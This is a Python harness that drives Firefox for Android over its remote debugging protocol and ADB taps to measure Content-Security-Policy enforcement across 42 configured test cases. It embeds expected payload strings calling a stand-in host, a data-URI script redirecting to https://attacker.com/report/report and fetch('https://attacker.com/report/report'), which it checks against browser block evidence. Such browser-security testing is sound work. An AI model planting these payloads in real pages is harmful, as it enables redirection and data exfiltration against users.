"""Execute only the 42 previously skipped Firefox rows using existing-profile RDP.

RDP replaces content instrumentation only. Original HTML, CSP, native link taps,
named-iframe setup, popup handler, collector payload and Back probe are reused.
No Firefox launcher or GeckoDriver is invoked.
"""
import argparse
import hashlib
import json
import re
import sys
import time
import traceback
import uuid
from pathlib import Path
import xml.etree.ElementTree as ET
from urllib.parse import urlencode

import csp_expansion as x
import run_mobile_interactions as m
from browser_final import DOC, POPUP
from csp_completion import inline_scripts, target_point
from firefox_rdp import RDP


def resources(packets, kind):
    result = []
    for packet in packets:
        if packet.get('type') == 'resources-available-array':
            for name, values in packet.get('array', []):
                if name == kind:
                    result.extend(dict(v, _packet_actor=packet['from']) for v in values)
    return result


def child_security_errors(errors, href, inner_id):
    """Reject cached sibling diagnostics, warnings and non-CSP parser messages."""
    return [e for e in errors if (p:=e.get('pageError',{})).get('sourceName')==href
            and p.get('innerWindowID')==inner_id and p.get('error') is True
            and not p.get('warning') and p.get('category','').startswith('CSP_')]


def data_execution_witness(packets, href, parent_inner_id, parent_url=None):
    """Original inline location assignment, identified by Firefox's JS stack.

    Network navigation alone, a sibling frame and injected setup code cannot pass.
    The original sep_100 data URI has exactly one script at line 1, column 9.
    """
    exact="data:text/html,<script>window.location='https://attacker.com/report/report'</script>"
    if href!=exact:return []
    frames=[p['target'] for p in packets if p.get('type')=='target-available-form'
            and p['target'].get('url')==href and not p['target'].get('isTopLevelTarget')
            and p['target'].get('topInnerWindowId')==parent_inner_id]
    traces=resources(packets,'network-event-stacktrace')
    events=resources(packets,'network-event')
    proof=[]
    for frame in frames:
        for event in events:
            if not (event.get('url')==x.TARGET and event.get('method')=='GET'
                    and event.get('browsingContextID')==frame['browsingContextID']
                    and event.get('cause',{}).get('type')=='subdocument'):continue
            for trace in traces:
                last=trace.get('lastFrame',{})
                if (trace.get('resourceId')==event.get('stacktraceResourceId')
                    and trace.get('stacktraceAvailable') is True
                    and trace.get('_packet_actor')==frame['actor']
                    and last.get('filename')==href and last.get('lineNumber')==1
                    and last.get('columnNumber')==9 and last.get('functionName') is None):
                    proof.append(dict(child_target=frame,network_event=event,original_script_stack=trace))
        # D11 permits the original inline script but frame-src data: blocks its
        # HTTPS navigation before a network-event resource is published. Firefox
        # still publishes the original script's network stack. Require that stack
        # AND the enforced target-specific frame-src diagnostic on this parent.
        if parent_url==x.BASE+'/expansion/fixture/firefox_D_named_iframe_D11':
            blocks=[e for e in resources(packets,'error-message') if
                    (p:=e.get('pageError',{})).get('innerWindowID')==parent_inner_id
                    and p.get('sourceName')==parent_url and p.get('error') is True
                    and not p.get('warning') and p.get('category','').startswith('CSP_')
                    and '(frame-src)' in p.get('errorMessage','')
                    and 'frame-src data:' in p.get('errorMessage','') and x.TARGET in p.get('errorMessage','')]
            for trace in traces:
                last=trace.get('lastFrame',{})
                if (blocks and trace.get('stacktraceAvailable') is True
                    and trace.get('_packet_actor')==frame['actor']
                    and last.get('filename')==href and last.get('lineNumber')==1
                    and last.get('columnNumber')==9 and last.get('functionName') is None):
                    proof.append(dict(child_target=frame,original_script_stack=trace,frame_navigation_block=blocks))
    return proof


class Tab:
    def __init__(self, r, descriptor):
        self.r = r
        self.descriptor = descriptor
        self.offset = len(r.packets)
        watcher = r.call(descriptor['actor'], 'getWatcher',
                         isServerTargetSwitchingEnabled=True, isPopupDebuggingEnabled=True)
        self.watcher = watcher['actor']
        required = ['error-message', 'network-event', 'network-event-stacktrace', 'document-event']
        assert all(watcher['traits']['resources'].get(k) for k in required)
        r.call(self.watcher, 'watchTargets', targetType='frame')
        r.call(self.watcher, 'watchResources', resourceTypes=required)

    def targets(self):
        forms = {}
        for p in self.r.packets[self.offset:]:
            if p.get('type') == 'target-available-form' and p.get('from') == self.watcher:
                forms[p['target']['actor']] = p['target']
            elif p.get('type') == 'target-destroyed-form' and p.get('from') == self.watcher:
                forms.pop(p['target']['actor'], None)
        return list(forms.values())

    def top(self, url=None):
        matches = [f for f in self.targets() if f.get('isTopLevelTarget') and not f.get('isPopup')
                   and (url is None or f.get('url') == url)]
        if len(matches) != 1: raise RuntimeError('Need one live parent target: '+str(matches))
        return matches[0]

    def read(self, target=None, expression=DOC):
        return self.r.evaluate((target or self.top())['consoleActor'], expression)

    def js(self, code, target=None):
        return self.read(target, '(()=>{'+code+'})()')

    def navigate(self, url):
        # Verify the actual new WindowGlobal and DOM instead of relying on the
        # descriptor's occasionally missing waitForLoad completion response.
        self.r.call(self.descriptor['actor'], 'navigateTo', url=url, waitForLoad=False)
        return self.await_url(url)

    def await_url(self, url):
        def loaded():
            self.r.drain(.2)
            try:target=self.top(url)
            except RuntimeError:return None
            return target if self.read(target,'document.readyState')=='complete' else None
        return x.wait(loaded)

    def snapshot(self, target=None):
        return json.loads(self.read(target))

    def headers(self, url):
        self.r.drain(.5)
        found = [e for e in resources(self.r.packets[self.offset:], 'network-event') if e.get('url') == url]
        if not found: raise RuntimeError('Missing actual Firefox network response '+url)
        e = found[-1]
        headers = self.r.call(e['actor'], 'getResponseHeaders')
        return dict(network_event=e, response=headers)


def fetch_url(spec, run):
    if spec['policy_id'].startswith('L'):
        return x.BASE+'/render/sep_134?'+urlencode(dict(adapt='mobile',csp=spec['exact_csp_header'],run_id=run,case_id=spec['configuration_id'],bf=1))
    if spec['policy_id']=='B0':return x.BASE+'/expansion/regression/back_start.html'
    return x.BASE+'/expansion/fixture/'+spec['configuration_id']


def tap(d, out, resource):
    # Same native accessibility selector and ADB touchscreen tap as Browser.tap.
    for attempt in range(15):
        xml=m.snap(d,out,'before_tap_'+str(attempt))
        try:point=target_point(xml,resource);break
        except RuntimeError as exc:
            if 'found 0' not in str(exc) or attempt==14:raise
            time.sleep(.5)
    x.adb('shell','input','touchscreen','tap',str(point['x']),str(point['y']))
    time.sleep(.5)
    return point


def native_parent(d, out, title, child_href=None):
    """Native equivalent of close-child/switch-parent cleanup; exact owned card only."""
    from firefox_m4_native import view_state
    tree=ET.fromstring(m.snap(d,out,'cleanup_before'))
    if view_state(tree)!='TAB_TRAY':
        m.tray(d,'firefox',out,'cleanup_tab_tray')
        tree=ET.fromstring(d.page_source)
    if child_href:
        cards=x.firefox_tab_cards(tree,child_href)
        if len(cards)!=1:raise RuntimeError('Need one owned child card for cleanup')
        buttons=[n for n in cards[0].iter() if n.get('class')=='android.widget.Button'
                 and n.get('content-desc')=='Close tab '+child_href and n.get('clickable')=='true']
        if len(buttons)!=1:raise RuntimeError('Need one distinct owned child Close control')
        x.dump(out/'cleanup_child_control.json',dict(child_href=child_href,card=cards[0].attrib,close=buttons[0].attrib))
        m.touch(d,*m.center(buttons[0]))
        tree=ET.fromstring(m.snap(d,out,'cleanup_after_close'))
    cards=x.firefox_tab_cards(tree,title)
    if len(cards)!=1:raise RuntimeError('Need one safe parent card for cleanup')
    x.dump(out/'cleanup_parent_card.json',dict(title=title,card=cards[0].attrib))
    if cards[0].get('checked')=='true':
        # Closing the selected child already selected its parent in Fenix.
        # Back dismisses the overview of that verified current tab; it is cleanup,
        # outside the measured link/Back interaction and never a page navigation.
        d.press_keycode(4)
    else:m.touch(d,*m.center(cards[0]))
    end=time.monotonic()+8
    while time.monotonic()<end:
        if view_state(ET.fromstring(d.page_source))!='TAB_TRAY':break
        time.sleep(.3)
    tree=ET.fromstring(m.snap(d,out,'cleanup_return'))
    if view_state(tree)=='TAB_TRAY':raise RuntimeError('Native cleanup remained in tab overview')
    if not any(n.get('class')=='android.webkit.WebView' for n in tree.iter()):
        raise RuntimeError('Native cleanup did not expose webpage')


def inline_probe(tab):
    scripts=inline_scripts()
    policy=tab.js(scripts['policy'])
    assert policy=="script-src 'none';"
    tab.js(scripts['setup']);tab.js(scripts['probe']);tab.r.drain(.7)
    executed=tab.js(scripts['executed'])
    violations=json.loads(tab.read(expression='JSON.stringify(window.__cspViolations)'))
    tab.js(scripts['cleanup'])
    return dict(policy=policy,executed=executed,violations=violations,
                blocked=executed is False and any(v.get('disposition')=='enforce' and
                v.get('effectiveDirective') in {'script-src','script-src-elem'} and
                v.get('blockedURI')=='inline' for v in violations))


def run_case(d,r,tab,spec,out,protected):
    cid=spec['configuration_id'];policy=spec['policy_id'];run=uuid.uuid4().hex
    result=dict(configuration_id=cid,policy_id=policy,browser='firefox',run_id=run,
                status='INCONCLUSIVE',executed=False,browser_enforcement_evidence=False,
                exact_csp_header=spec['exact_csp_header'],fixture_sha256=spec['fixture_hash'],
                expected_behavior=spec['expected_behavior'],method='Existing-profile Firefox Android USB RDP + existing native input')
    offset=len(r.packets);requests=len(r.requests)
    try:
        url=fetch_url(spec,run);result['url']=url
        raw,headers=x.get(url.replace(x.BASE,x.HOST))
        assert headers.get('Content-Security-Policy','')==spec['exact_csp_header']
        result.update(delivered_html_sha256=hashlib.sha256(raw).hexdigest(),server_response_headers=headers)
        parent=tab.navigate(url)
        result['before']=tab.snapshot(parent)
        result['user_agent']=tab.read(parent,'navigator.userAgent')
        result['browser_document_response']=tab.headers(url)
        browser_header={h['name'].lower():h['value'] for h in result['browser_document_response']['response']['headers']}.get('content-security-policy','')
        assert browser_header==spec['exact_csp_header'],'Actual browser CSP delivery differs'
        result['browser_delivered_policy_verified']=True
        if policy=='B0':
            result['before_probe']=inline_probe(tab)
            result['gesture']=tap(d,out,'go-page-2');result['executed']=True
            second=tab.await_url(x.BASE+'/expansion/regression/back_second.html')
            result['second_page']=tab.snapshot(second);m.snap(d,out,'second_page')
            x.adb('shell','input','keyevent','4');result['native_back_performed']=True
            tab.await_url(url)
            result['after_probe']=inline_probe(tab)
            result['status']='PASS' if result['before_probe']['blocked'] and result['after_probe']['blocked'] else 'FAIL' if result['after_probe']['executed'] else 'INCONCLUSIVE'
            result['browser_enforcement_evidence']=result['status']=='PASS'
            return result
        if policy=='J0':
            result['meta_policy']=tab.read(parent,"document.querySelector('meta[http-equiv=\"Content-Security-Policy\"]').content")
            interaction=len(r.packets)
            result['gesture']=tap(d,out,'target-link');result['executed']=True;r.drain(1)
            errors=resources(r.packets[interaction:],'error-message')
            result['browser_errors']=errors
            blocks=[e for e in errors if e.get('pageError',{}).get('category','').startswith('CSP_') and 'javascript' in e.get('pageError',{}).get('errorMessage','').lower()]
            result.update(script_blocks=blocks,browser_enforcement_evidence=bool(blocks),status='PASS' if blocks else 'INCONCLUSIVE')
            return result
        if policy.startswith('D'):
            tab.js("const f=document.createElement('iframe');f.name='altFrame';f.id='altFrame';document.body.appendChild(f);document.querySelector('#a1').target='altFrame';")
        href=tab.read(parent,"document.querySelector('#a1').href");result['href']=href
        if not policy.startswith('D'):assert href.startswith('blob:')
        if spec['existing_interaction']=='popup':
            # Existing nonce-bearing real script element, rather than direct eval of handler.
            tab.js("const s=document.createElement('script');s.nonce='123';s.textContent="+json.dumps(POPUP)+";document.head.appendChild(s)")
        before_tabs={t['browserId'] for t in r.call('root','listTabs')['tabs']}
        interaction=len(r.packets)
        result['gesture']=tap(d,out,'a1');result['executed']=True;r.drain(1)
        if policy in {'D4','D5','D7','D9','D11'}:
            proof=data_execution_witness(r.packets[interaction:],href,parent['innerWindowId'],url)
            deadline=time.monotonic()+5
            while not proof and time.monotonic()<deadline:
                r.drain(.3)
                proof=data_execution_witness(r.packets[interaction:],href,parent['innerWindowId'],url)
            result['execution_witness']=proof
            if proof:
                result.update(status='PASS',browser_enforcement_evidence=True,
                              original_payload_verified=True,
                              original_payload_verification_method='Exact unchanged data URI, child WindowGlobal identity, and Firefox original inline-script stack linked by network resource ID')
                return result
        child=None
        candidates=[t for t in tab.targets() if t.get('url')==href and t['actor']!=parent['actor']]
        child_tab=None
        if not policy.startswith('D'):
            def loaded_child():
                ts=r.call('root','listTabs')['tabs']
                return ts if any(t['browserId'] not in before_tabs and t.get('url')==href for t in ts) else None
            tabs=x.wait(loaded_child,12)
            result['tabs_after_interaction']=tabs
            own=[t for t in tabs if t['browserId'] not in before_tabs and t.get('url')==href]
            if len(own)==1:
                child_tab=Tab(r,own[0]);r.drain(.3)
                candidates=[f for f in child_tab.targets() if f.get('url')==href]
        if len(candidates)==1:
            child=candidates[0]
            result['child_target']=child
            result['child_document']=json.loads(r.evaluate(child['consoleActor'],DOC))
        doc=result.get('child_document')
        errors=resources(r.packets[interaction:],'error-message')
        result['browser_errors']=errors
        errors=child_security_errors(errors,href,child['innerWindowId']) if child else []
        result['attributed_child_errors']=errors
        script_blocks=[e for e in errors if e.get('pageError',{}).get('category','').startswith('CSP_') and 'inline script' in e['pageError'].get('errorMessage','').lower() and re.search(r'(script-src|default-src)',e['pageError'].get('errorMessage',''))]
        connect_blocks=[e for e in errors if e.get('pageError',{}).get('category','').startswith('CSP_') and re.search(r'(connect-src|default-src)',e['pageError'].get('errorMessage','')) and 'https://attacker.com/report/report' in e['pageError'].get('errorMessage','') and 'inline script' not in e['pageError'].get('errorMessage','').lower()]
        result.update(script_blocks=script_blocks,connect_blocks=connect_blocks)
        loaded=bool(doc and doc['url']==href and doc['ready']=='complete')
        expected="window.location='https://attacker.com/report/report'" if policy.startswith('D') else "fetch('https://attacker.com/report/report')"
        verified=bool(loaded and doc.get('scripts')==[dict(text=expected,nonce='123' if policy.startswith('N') else '')])
        result.update(exact_child_loaded=loaded,original_payload_verified=verified)
        if policy.startswith('D'):
            # Navigation alone is never sufficient. Preserve stack evidence for review.
            network=resources(r.packets[interaction:],'network-event')
            attempts=[e for e in network if e.get('url')==x.TARGET]
            result['navigation_candidates']=attempts
            for e in attempts:
                try:
                    if child:e['execution_stack']=r.call(child['networkContentActor'],'getStackTrace',resourceId=e['stacktraceResourceId'])
                except Exception as exc:e['stack_error']=str(exc)
            result['status']=x.data_verdict(policy in {'D4','D5','D7','D9','D11'},loaded,verified,script_blocks,[])
            if policy in {'D4','D5','D7','D9','D11'}:result['reason']='Original data-URI script execution requires an attributable execution witness; navigation alone is insufficient.'
        elif policy.startswith('L'):
            events=json.loads(x.get(x.HOST+'/api/events?'+urlencode(dict(run_id=run,case_id=cid)))[0])
            result['collector_events']=events
            reports=[e for e in events if e['event_type']=='report']
            local_connect=[e for e in errors if e.get('pageError',{}).get('category','').startswith('CSP_') and 'connect-src' in e['pageError'].get('errorMessage','') and '/report/report?' in e['pageError'].get('errorMessage','')]
            executed=loaded and doc.get('script_executed') is True and len(doc.get('scripts',[]))==1 and '/report/report?run_id='+run in doc['scripts'][0]['text']
            result.update(payload_executed=executed,connect_blocks=local_connect)
            result['status']=x.connection_verdict(policy in {'L1','L2','L4','L5'},executed,local_connect,reports)
        else:
            blocked=policy in {'N1','E0','E1','E3','E5','E6','E9'}
            result['status']='PASS' if verified and (script_blocks if blocked else connect_blocks) else 'FAIL' if verified and (connect_blocks if blocked else script_blocks) else 'INCONCLUSIVE'
        result['browser_enforcement_evidence']=result['status']=='PASS'
        return result
    except Exception as exc:
        result.update(reason=str(exc),traceback=traceback.format_exc())
        return result
    finally:
        try:m.snap(d,out,'after_interaction')
        except Exception as exc:result['snapshot_error']=str(exc)
        x.dump(out/'rdp_raw.json',dict(requests=r.requests[requests:],packets=r.packets[offset:]))
        x.dump(out/'result.json',result)
        # RDP target.focus affects Gecko focus, not Fenix tab selection. Close/switch
        # through existing native tab controls and stop if the transition is unclear.
        try:
            tabs=r.call('root','listTabs')['tabs']
            owned=[t for t in tabs if t['browserId'] not in protected and t['browserId']!=tab.descriptor['browserId']]
            if owned:
                assert len(owned)==1 and owned[0]['url']==result.get('href'),'Ambiguous child ownership'
                native_parent(d,out,result['before'].get('title','Document'),owned[0]['url'])
        except Exception as exc:
            result['cleanup_failed']=True
            x.dump(out/'cleanup_issue.json',dict(error=str(exc)))


def main():
    ap=argparse.ArgumentParser(description=__doc__)
    ap.add_argument('--root',required=True,type=Path);ap.add_argument('--port',required=True,type=int)
    ap.add_argument('--only',nargs='+');ap.add_argument('--exclude',nargs='+',default=[]);ap.add_argument('--work-browser-id',type=int);ap.add_argument('--cleanup-href');args=ap.parse_args()
    specs=[s for s in x.load_matrix() if s['browser']=='firefox' and not s['policy_id'].startswith('M')]
    assert len(specs)==42
    if args.only:specs=[s for s in specs if s['configuration_id'] in args.only]
    specs=[s for s in specs if s['configuration_id'] not in args.exclude]
    assert specs
    root=args.root.resolve()
    health=json.loads(x.get(x.HOST+'/health')[0])
    assert Path(health['event_db']).resolve()==root/'events.sqlite3','Collector must use this isolated evidence directory'
    r=RDP(args.port);d=None
    batch=uuid.uuid4().hex[:8]
    x.dump(root/('implementation_'+batch+'.json'),{str(p):hashlib.sha256(p.read_bytes()).hexdigest()
           for p in [Path(__file__).resolve(),Path(__file__).with_name('firefox_rdp.py'),Path(__file__).with_name('csp_expansion.py')]})
    try:
        initial=r.call('root','listTabs')['tabs'];protected={t['browserId'] for t in initial}
        x.dump(root/('tabs_before_'+batch+'.json'),initial)
        d=m.session('firefox');m.snap(d,root,'before_work_tab_'+batch)
        if args.cleanup_href:
            own_hrefs={json.loads(p.read_text()).get('href') for p in (root/'trials').glob('*/result.json')}
            assert args.cleanup_href in own_hrefs,'Cleanup href was not created by this task'
            native_parent(d,root,'Document',args.cleanup_href)
        elif args.work_browser_id:
            from firefox_m4_native import view_state
            if view_state(ET.fromstring(d.page_source))=='TAB_TRAY':
                native_parent(d,root,'Document')
        if args.work_browser_id:
            # Explicit reuse is limited to a work tab proven created by this task's raw session.
            own=set()
            for log in root.glob('rdp_session_*.json'):
                packets=json.loads(log.read_text())['packets']
                lists=[p['tabs'] for p in packets if 'tabs' in p]
                if lists:
                    baseline={t['browserId'] for t in lists[0]}
                    own.update(t['browserId'] for ts in lists[1:] for t in ts if t['browserId'] not in baseline)
            assert args.work_browser_id in own,'Work-tab ownership is not established'
            work=[t for t in initial if t['browserId']==args.work_browser_id]
            protected.discard(args.work_browser_id)
        else:
            matches=[n for n in m.nodes(d) if m.text_is(n,'New tab') and n.get('clickable')=='true']
            assert len(matches)==1,'Need one actual native New tab button'
            m.touch(d,*m.center(matches[0]))
            url=fetch_url(specs[0],uuid.uuid4().hex)
            m.address(d,'firefox',url)
            def loaded_work():
                matches=[t for t in r.call('root','listTabs')['tabs'] if t['browserId'] not in protected and t.get('url')==url]
                return matches or None
            work=x.wait(loaded_work)
        assert len(work)==1,'Need one newly created work tab'
        tab=Tab(r,work[0])
        for spec in specs:
            out=root/'trials'/(spec['configuration_id']+'_'+uuid.uuid4().hex[:8]);out.mkdir()
            result=run_case(d,r,tab,spec,out,protected)
            print(json.dumps(dict(configuration_id=spec['configuration_id'],status=result['status'],executed=result['executed'],reason=result.get('reason'),path=str(out))),flush=True)
            if not result['executed'] or result.get('cleanup_failed'):
                raise RuntimeError('Stopped on first missing interaction or failed native cleanup; see '+str(out))
        x.dump(root/('tabs_after_'+batch+'.json'),r.call('root','listTabs')['tabs'])
    finally:
        x.dump(root/('rdp_session_'+batch+'.json'),dict(requests=r.requests,packets=r.packets))
        r.close()
        if d:d.quit()


if __name__=='__main__':main()
